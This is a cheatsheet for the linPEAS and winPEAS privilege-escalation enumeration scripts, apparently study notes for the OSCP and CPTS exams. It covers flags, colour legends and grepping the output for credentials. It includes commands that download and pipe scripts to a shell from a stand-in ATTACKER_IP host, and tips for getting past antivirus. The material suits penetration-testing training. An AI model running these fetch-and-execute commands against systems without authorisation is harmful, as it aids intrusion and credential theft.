# linPEAS / winPEAS — Cheatsheet

**PEASS-ng** (Privilege Escalation Awesome Scripts Suite) gives you two enumeration scripts: **linPEAS** for Linux/macOS and **winPEAS** for Windows. Each runs hundreds of privesc checks in one go and colour-codes what looks exploitable.

They **find** things — they don't tell you how to exploit them. Take each highlighted finding to the decision process in [[linux]] or [[windows]].

Download: [github.com/peass-ng/PEASS-ng/releases](https://github.com/peass-ng/PEASS-ng/releases) — grab `linpeas.sh`, `winPEASx64.exe`, `winPEASx86.exe` and `winPEAS.bat` before the exam so you're not relying on internet access.

> **Flags change between releases.** The ones below are the commonly used options — confirm with `./linpeas.sh -h` / `winPEASx64.exe -h` on the version you've downloaded.

---

## Are they allowed on the exams?

|Exam|Status|
|---|---|
|**OSCP**|✅ Allowed **as enumeration tools**. ❌ Automated **exploitation** is banned — OffSec failed a candidate whose chain used a linPEAS check that exploited a sudo-token issue automatically (grade later reversed, with a warning that it won't be lenient again). **Rule: linPEAS finds, you exploit by hand.** Re-read the official exam guide/FAQ before booking — the restricted-tools list changes.|
|**CPTS**|✅ Taught in the course and expected. The exam rules are shown when you start — read them. What's graded is your understanding and your report, so you still need to explain each finding.|

---

## linPEAS

### Get it on the box and run it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
python3 -m http.server 8000

# ── TARGET MACHINE — option 1: in memory, nothing saved but the log
curl -s http://ATTACKER_IP:8000/linpeas.sh | sh | tee /tmp/lp.txt

# ── TARGET MACHINE — option 2: save, then run
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh | tee /tmp/lp.txt
```

> **Always `tee` the output.** It's thousands of lines and won't fit your scrollback. `tee` shows it live **and** saves it to grep later.

No `curl`/`wget`? → [[file_transfers]] (bash `/dev/tcp`, nc, base64).

### Useful options

|Flag|What it does|When|
|---|---|---|
|_(none)_|Default checks|Most of the time|
|`-q`|No banner|Cleaner logs|
|`-N`|No colours|When saving to a file you'll read in an editor|
|`-s`|Superfast / stealthier — skips slow checks|Time pressure or a fragile shell|
|`-e`|Extra enumeration|Default run found nothing|
|`-a`|All checks, incl. process monitoring and su brute-forcing|⚠️ Slow and noisy; brute-forcing is borderline on OSCP — skip it|
|`-P <pass>`|Use a known password for `sudo -l` checks|After you find the user's password|
|`-r`|Search for API-key regexes|When hunting tokens/keys|
|`-o <checks>`|Run only selected sections|Re-running one area|

### Reading the colours

linPEAS prints its legend at the top of the run.

|Colour|Meaning|Action|
|---|---|---|
|**Red text on yellow background**|**95–99% a privesc vector**|Look at these **first**|
|**Red**|Interesting — worth checking|Investigate after the yellow ones|
|**Light cyan**|Users with a login shell|Targets for password reuse|
|**Blue**|Users without a shell / mounted devices|Context|
|**Green**|Common / expected|Usually skip|
|**Magenta**|Your current user|Context|

> To keep colours when re-reading the saved file: `less -R /tmp/lp.txt`.

### Grepping the saved output

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
grep -a -E "95%|99%" /tmp/lp.txt                       # the highest-confidence lines
grep -a -iE "NOPASSWD|writable" /tmp/lp.txt
grep -a -A15 "Cron jobs" /tmp/lp.txt
grep -a -iA3 "password" /tmp/lp.txt                    # creds found in configs/logs/history
grep -a -A20 "Interesting writable files" /tmp/lp.txt
```

`-a` makes grep treat the colour-coded file as text.

### Notices that aren't errors

- **"regexes for API keys aren't activated, use -r"** — a feature notice, not a failure. Ignore it.
- **Kernel CVE lists are heuristic.** "Version below the fixed version" doesn't mean exploitable (back-ported patches, module disabled, wrong arch). Kernel exploits are a **last resort** — they can crash the box.

---

## winPEAS

### Which build?

|File|Use when|
|---|---|
|`winPEASx64.exe`|64-bit Windows (most targets) — check `systeminfo` → _System Type_|
|`winPEASx86.exe`|32-bit Windows|
|`winPEASany.exe`|Unsure of arch (needs .NET 4)|
|`winPEAS.bat`|`.exe` blocked or no .NET — fewer checks, no colours|

### Get it on the box and run it

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
iwr http://ATTACKER_IP:8000/winPEASx64.exe -OutFile C:\Windows\Temp\wp.exe
C:\Windows\Temp\wp.exe

# ── or straight from your SMB share (nothing written to the target's disk)
\\ATTACKER_IP\share\winPEASx64.exe
```

SMB share setup and other methods → [[file_transfers]].

### Useful options

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
C:\Windows\Temp\wp.exe quiet                    # no banner
C:\Windows\Temp\wp.exe log                      # also write output to out.txt in the current dir
C:\Windows\Temp\wp.exe > C:\Windows\Temp\wp.txt # plain redirect (colour codes become junk)

# one area only — faster, easier to read
C:\Windows\Temp\wp.exe systeminfo
C:\Windows\Temp\wp.exe userinfo
C:\Windows\Temp\wp.exe servicesinfo
C:\Windows\Temp\wp.exe windowscreds
C:\Windows\Temp\wp.exe filesinfo
```

> **No colours in your reverse shell?** winPEAS needs virtual-terminal support enabled in the console. Run this once, then open a **new** shell:
> 
> ```powershell
> REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1
> ```
> 
> Over a plain netcat shell you may still see raw escape codes — `rlwrap nc` on your side, or just save to a file and read it with `less -R` on your box.

### Reading the colours

winPEAS prints its legend at the top of the run.

|Colour|Meaning|Action|
|---|---|---|
|**Red**|Special privilege over an object, or a misconfiguration|Investigate **first**|
|**Green**|A protection is enabled / well configured|Skip — it's telling you this is **secure**|
|**Cyan**|Active users|Context|
|**Blue**|Disabled users|Context|
|**Light yellow**|Links / paths to follow up|Reference|

> **Beginner trap:** green looks "good" — but in winPEAS green means _safe_, not _exploitable_.

### Sections that usually matter

Work red findings in these first: **Token privileges** (SeImpersonate etc.), **Services** (unquoted paths, modifiable services/binaries), **AlwaysInstallElevated**, **Credentials** (Winlogon, saved creds, unattend files, PS history), **Scheduled tasks**, **Missing patches**.

### winPEAS caught by AV?

1. Try `winPEAS.bat` (script, fewer signatures) or run from your SMB share.
2. Use PowerShell alternatives: **PrivescCheck** (`Invoke-PrivescCheck`) → [[windows]].
3. Fall back to the manual first-pass block in [[windows]] — it covers the highest-value checks with built-in commands.

---

## Exam Tips (CPTS / OSCP)

- **Start it, then work manually while it runs** — don't sit watching it.
- **Save the output** (`tee` / `log`) and grep it; re-run individual sections rather than the whole thing.
- **Top-confidence colours first:** linPEAS red-on-yellow, winPEAS red.
- **Verify every finding by hand** before exploiting — and document the manual command, not "linpeas said so". That's what both reports need, and what keeps you inside OSCP's rules.
- **Have offline copies** of every build before the exam starts.